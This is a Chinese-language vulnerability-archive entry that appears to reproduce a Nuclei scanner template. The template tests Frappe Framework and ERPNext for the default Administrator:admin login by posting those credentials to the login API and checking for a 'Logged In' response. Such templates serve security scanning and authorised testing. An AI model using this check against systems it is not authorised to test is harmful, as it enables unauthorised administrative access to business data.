---
title: 'frappe-default-login: Frappe Framework - Default Login Credentials'
cve: ''
severity: 高危
type: ''
vendor: frappe
product: Frappe Framework
published: '2026-06-17'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/frappe/frappe-default-login.yaml
biupoc_url: https://poc.biu.life/ti/Jt30-5VS4AZXO2sO_G3-HD8OfesJKrO2AaUFKH_-8YOoKJ9iGzuhNssHDUbSSZ7zGW-MQdS7G7rRhYiTF0W4xjiuV5Mh1htOGYLfSdmZ
references: []
---

# frappe-default-login: Frappe Framework - Default Login Credentials

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Jt30-5VS4AZXO2sO_G3-HD8OfesJKrO2AaUFKH_-8YOoKJ9iGzuhNssHDUbSSZ7zGW-MQdS7G7rRhYiTF0W4xjiuV5Mh1htOGYLfSdmZ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Frappe Framework
- **收录日期**：2026-06-17
- **PoC 状态**：Public

## 描述

Frappe Framework (and ERPNext) is accessible using the default credentials Administrator:admin. Successful login exposes full administrative access to the ERP/CRM system and underlying data.

## PoC

```yaml
id: frappe-default-login

info:
  name: Frappe Framework - Default Login Credentials
  author: DhiyaneshDk
  severity: high
  description: |
    Frappe Framework (and ERPNext) is accessible using the default credentials Administrator:admin. Successful login exposes full administrative access to the ERP/CRM system and underlying data.
  reference:
    - https://frappeframework.com
    - https://docs.erpnext.com
  metadata:
    verified: true
    max-request: 1
  tags: default-login,frappe,erpnext

http:
  - method: POST
    path:
      - "{{BaseURL}}/api/method/login"

    headers:
      Content-Type: application/x-www-form-urlencoded
      Accept: application/json

    body: "usr=Administrator&pwd=admin"

    matchers-condition: and
    matchers:
      - type: word
        words:
          - "Logged In"
          - "full_name"
        part: body
        condition: and

      - type: status
        status:
          - 200

    extractors:
      - type: json
        name: full_name
        json:
          - ".full_name"
        part: body
# digest: 4b0a00483046022100ed57fc47988c3b3c1adf442caa81fd382f64028d51b25ce238755ce05a763cd7022100fa8c8778b1a571da9179468f45036c45c32504541b0a73971ffcacff81d98523:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_frappe-default-login-frappe-framework-default-login-credentials.yaml`](../../pocs/2026/2026_frappe-default-login-frappe-framework-default-login-credentials.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/frappe/frappe-default-login.yaml
- 无
